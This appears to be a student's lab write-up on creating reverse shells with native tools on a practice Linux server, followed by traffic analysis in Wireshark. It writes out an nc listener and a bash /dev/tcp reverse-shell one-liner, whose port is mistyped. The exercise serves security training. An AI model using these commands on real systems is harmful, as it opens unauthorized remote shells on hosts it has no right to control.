# Lab 8.2 - Reverse Shells
* 💡A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.
* In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems

## Bash Reverse Shell on Linux
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
2. Determine your DHCP address for your kali vm's eth0 (not wg0)
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session.
* Open 2 terminal windows

```
// Terminal Window 1
ssh sarah.fornaldes@cyber@10.0.17.200
```
```
// Terminal Window 2
ip a
nc -nlvp 4449
```
```
// Terminal Window 1
/bin/bash -i >& /dev/tcp/10.0.17.106/449. 0>&1
```
<img width="1196" alt="Deliverable 0" src="https://user-images.githubusercontent.com/60114072/199280568-f99ea79b-6ab1-4dd2-959c-fd296144ee7a.png">

## Traffic Analysis of bash reverse shell
###  Deliverable 1.  Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session.  Provide a screenshot showing the followed tcp stream, similar to the screenshot below.
* Open Wiresharl
